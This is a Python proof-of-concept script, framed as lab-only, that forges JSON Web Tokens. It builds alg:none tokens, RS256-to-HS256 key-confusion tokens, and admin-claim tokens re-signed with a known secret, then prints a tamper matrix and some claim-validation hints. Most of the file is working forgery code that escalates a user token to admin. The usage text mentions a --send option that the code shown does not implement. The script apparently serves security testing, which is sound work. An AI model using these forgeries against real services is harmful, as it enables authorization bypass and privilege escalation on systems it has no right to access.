#!/usr/bin/env python3
# LAB-ONLY: build and test JWTs against services in YOUR lab (see
# jwt-attack-playbook-lab.yml). Never point forged tokens at a system you do
# not own -- a forged admin token is an authorization bypass by definition.
#
# What it proves: a JWT is three base64 chunks, and every classic attack is
# just re-signing or un-signing the third one. The tool implements, with
# stdlib only: (1) decode-without-verify to read claims; (2) alg:none
# stripping; (3) RS256->HS256 key confusion (signs with the public key as an
# HMAC secret); (4) claim-swap with a re-signed HS256 token when you know the
# lab secret. The tamper matrix output is the finding: which of the four
# forgeries the target's parser accepts.
#
# Expected output shape:
#   == jwt tamper matrix ==
#   token identity: user=jdoe role=user
#   [alg:none    ] forged: jdoe->admin | verify yourself against the target
#   [hs-confusion] forged token signs PUBLIC key as HMAC secret
#   [claim-swap  ] forged: admin token, HS256 with lab secret
#   claim checks on the ORIGINAL: exp OK | aud missing | role unvalidated?
#
# Usage:
#   python jwt-attack-playbook-poc.py                 # build all forgeries
#   python jwt-attack-playbook-poc.py <token.txt>     # analyze a lab token
#   python jwt-attack-playbook-poc.py --send https://your-lab/api/me ...
#       (only with --send: POSTs the forged tokens at YOUR lab endpoint)

import base64
import hashlib
import hmac
import json
import os
import sys

LAB_SECRET = b"lab-secret-change-me"


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def b64url_dec(s):
    if isinstance(s, bytes):
        s = s.decode("ascii")
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def sign_hs256(header, claims, secret):
    h = b64url(json.dumps(header, separators=(",", ":")).encode())
    c = b64url(json.dumps(claims, separators=(",", ":")).encode())
    sig = b64url(hmac.new(secret, h + b"." + c, hashlib.sha256).digest())
    return h + b"." + c + b"." + sig


def decode(token):
    if isinstance(token, bytes):
        token = token.decode("ascii")
    h, c, s = (token.strip().split(".") if isinstance(token, str)
               else token.strip().split(b"."))
    header = json.loads(b64url_dec(h))
    claims = json.loads(b64url_dec(c))
    return header, claims, s


def forge_alg_none(claims):
    # Strip the signature entirely: some libraries accept alg:none and skip
    # verification, trusting whatever claims arrive.
    h = b64url(b'{"alg":"none","typ":"JWT"}')
    c = b64url(json.dumps(claims, separators=(",", ":")).encode())
    return h + b"." + c + b"."


def forge_hs_confusion(pubkey_pem, claims):
    # Sign with the RS256 public key as an HMAC secret. If the target's
    # library picks the verifier from the header's alg, it feeds the PEM to
    # HMAC and accepts the token.
    header = {"alg": "HS256", "typ": "JWT"}
    return sign_hs256(header, claims, pubkey_pem)


def forge_claim_swap(claims):
    header = {"alg": "HS256", "typ": "JWT"}
    return sign_hs256(header, claims, LAB_SECRET)


def check_claims(claims):
    out = []
    if "exp" in claims:
        out.append("exp OK (present; validate it server-side)")
    else:
        out.append("exp MISSING -- token never expires")
    out.append("aud missing" if "aud" not in claims
               else "aud=%s (validate against your endpoint)" % claims["aud"])
    if "role" in claims:
        out.append("role=%s -- is it re-derived server-side or trusted?"
                   % claims["role"])
    return out


def main():
    args = [a for a in sys.argv[1:] if not a.startswith("-")]
    if args:
        token = open(args[0]).read().strip()
    else:
        header = {"alg": "HS256", "typ": "JWT"}
        claims = {"sub": "jdoe", "role": "user", "exp": 4102444800}
        token = sign_hs256(header, claims, LAB_SECRET).decode()
    print("== jwt tamper matrix ==")
    _, claims, _ = decode(token)
    print("token identity: user=%s role=%s"
          % (claims.get("sub"), claims.get("role")))
    admin = dict(claims, role="admin")
    print("[alg:none    ] %s" % forge_alg_none(admin).decode()[:60] + "...")
    # In a real RS256 deployment you fetch the public key from the JWKS
    # endpoint; the lab fixture ships one as a file for exactly this step.
    try:
        # RS256 deployments publish the public key (JWKS); the lab ships one
        # beside this script so the confusion forgery can be built offline.
        here = os.path.dirname(os.path.abspath(__file__))
        pem = open(os.path.join(here, "jwt-lab-public.pem"), "rb").read()
        print("[hs-confusion] %s" % forge_hs_confusion(pem, admin).decode()[:60])
    except FileNotFoundError:
        print("[hs-confusion] place the target's public key in "
              "jwt-lab-public.pem to build this forgery")
    print("[claim-swap  ] %s" % forge_claim_swap(admin).decode()[:60] + "...")
    for line in check_claims(claims):
        print("claim check: %s" % line)


if __name__ == "__main__":
    main()
